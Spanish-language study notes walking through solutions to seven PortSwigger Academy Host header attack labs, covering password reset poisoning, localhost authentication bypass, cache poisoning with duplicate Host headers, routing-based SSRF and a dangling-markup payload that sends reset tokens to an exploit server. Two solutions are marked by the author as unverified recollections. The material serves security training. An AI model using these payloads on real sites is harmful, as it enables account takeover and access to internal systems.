---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/host-header"
formato: curso
leido: 
aliases:
  - PortSwigger Host header
tags:
  - dominio/web
---

# @portswigger-host-header-labs

## De qué va

Academy de PortSwigger, módulo **HTTP Host header attacks**. Siete labs: password reset poisoning, bypass de autenticación, cache poisoning por request ambiguo, SSRF basado en routing, y bypass de validación por estado de conexión. Ejes en [[MOC - Host header]].

## Progresión del módulo

Reset poisoning básico → bypass de auth (Host confiado) → cache poisoning por Host ambiguo → routing-based SSRF → SSRF por parsing defectuoso → bypass de validación por estado de conexión → reset poisoning por dangling markup.

## Labs

### Basic password reset poisoning

> [!example]- Solución
> **Aísla:** reset poisoning → [[Host header - envenenamiento del restablecimiento]]
>
> 1. El email de reset arma el link con el `Host` de la request que lo pide.
> 2. Lanzo "forgot password" de carlos pero cambio `Host: EXPLOIT-SERVER`.
> 3. El mail de carlos lleva un link apuntando a mi exploit server; cuando lo abre, su **token** aparece en mi access log.
> 4. Uso ese token en el reset real (`/forgot-password?temp-forgot-password-token=<token>`).
> 5. **Confirma:** seteo el password de carlos y entro.

^reset-basico

### Host header authentication bypass

> [!example]- Solución
> **Aísla:** bypass de auth → [[Host header - bypass de acceso por confianza]]
>
> 1. `/admin` solo se sirve "desde localhost": el back decide por el `Host`.
> 2. Cambio `Host: localhost`.
> 3. El back lo trata como petición interna y sirve el panel.
> 4. **Confirma:** `/admin` accesible; borro a carlos.

^auth-bypass

### Web cache poisoning via ambiguous requests

> [!example]- Solución
> **Aísla:** cache poisoning → [[Web cache - envenenamiento por entrada sin clave]]
>
> 1. Mando dos cabeceras `Host`: el cache usa una para la clave y el back la otra para armar un `<script src>` absoluto.
> 2. Pongo el segundo `Host` a mi exploit server: la respuesta cacheada referencia mi JS.
> 3. **Payload:** request con `Host: TARGET` y un segundo `Host: EXPLOIT-SERVER`; repetir hasta que la cache guarde la variante envenenada.
> 4. **Confirma:** las víctimas que piden la home cargan mi script (`alert`/exfil).

^cache-ambiguo

### Routing-based SSRF

> [!example]- Solución
> **Aísla:** SSRF por routing → [[Host header - SSRF por enrutamiento]]
>
> 1. El front-end **rutea** hacia el back según el `Host`: si lo apunto a una IP interna, el front me conecta ahí.
> 2. Barro el rango interno con Intruder sobre `Host: 192.168.0.§X§`.
> 3. La IP que devuelve algo distinto aloja el panel admin; cargo `/admin` con ese `Host`.
> 4. **Confirma:** borro a carlos en el admin interno.

^routing-ssrf

### SSRF via flawed request parsing

> [!example]- Solución
> **Aísla:** [[Host header - SSRF por enrutamiento]]
>
> 1. Acá el `Host` se valida, pero el front **rutea por la URL absoluta** de la request line, que no se valida igual.
> 2. Pongo una URL absoluta en la línea de request y dejo el `Host` legítimo para pasar la validación, pero el ruteo sigue la URL absoluta al interno.
> 3. **Payload:** `GET https://192.168.0.X/admin HTTP/1.1` con `Host: TARGET`.
> 4. **Confirma:** acceso al admin interno; borro a carlos.

^ssrf-parsing

### Host validation bypass via connection-state attack

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** estado de conexión → [[Host header - SSRF por enrutamiento]]
>
> 1. El server valida el `Host` **solo en la primera** request de una conexión keep-alive y reutiliza esa decisión para las siguientes.
> 2. En Repeater mando dos requests en la **misma conexión** (tab group, "Send group in sequence over single connection"): la 1ª con `Host` válido, la 2ª con el `Host` interno malicioso.
> 3. Desactivo la normalización de Repeater para que no toque las cabeceras.
> 4. **Confirma:** la 2ª request alcanza el interno. Verificar la config de conexión única contra el lab vivo.

^connection-state

### Password reset poisoning via dangling markup

> [!warning] Pasos de memoria — verificar contra el lab
> **Aísla:** [[Host header - envenenamiento del restablecimiento]] + [[XSS - dangling markup injection]]
>
> 1. El email de reset refleja un campo (p. ej. el `Host`/nombre) en el cuerpo HTML. No controlo el link entero, pero puedo inyectar **markup colgante**.
> 2. Inyecto algo como `"><img src='http://EXPLOIT-SERVER?` que deja un atributo abierto: el cliente de correo manda a mi server todo lo que sigue, incluido el token del link.
> 3. **Confirma:** el token de carlos llega a mi exploit server; lo uso para resetear. Verificar el campo reflejado exacto contra el lab vivo.

^reset-dangling

## Qué me llevo

- [ ] Validar → [[Host header - envenenamiento del restablecimiento]] · [[Host header - bypass de acceso por confianza]] · [[Host header - SSRF por enrutamiento]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Cabeceras de override (`X-Forwarded-Host`, `X-Host`, Host duplicado) → [[Host header cabeceras de confianza - matriz de referencia]]

## Notas

Connection-state y dangling markup quedan marcados. Reset poisoning cruza con [[@portswigger-authentication-labs]] (lab "via middleware").
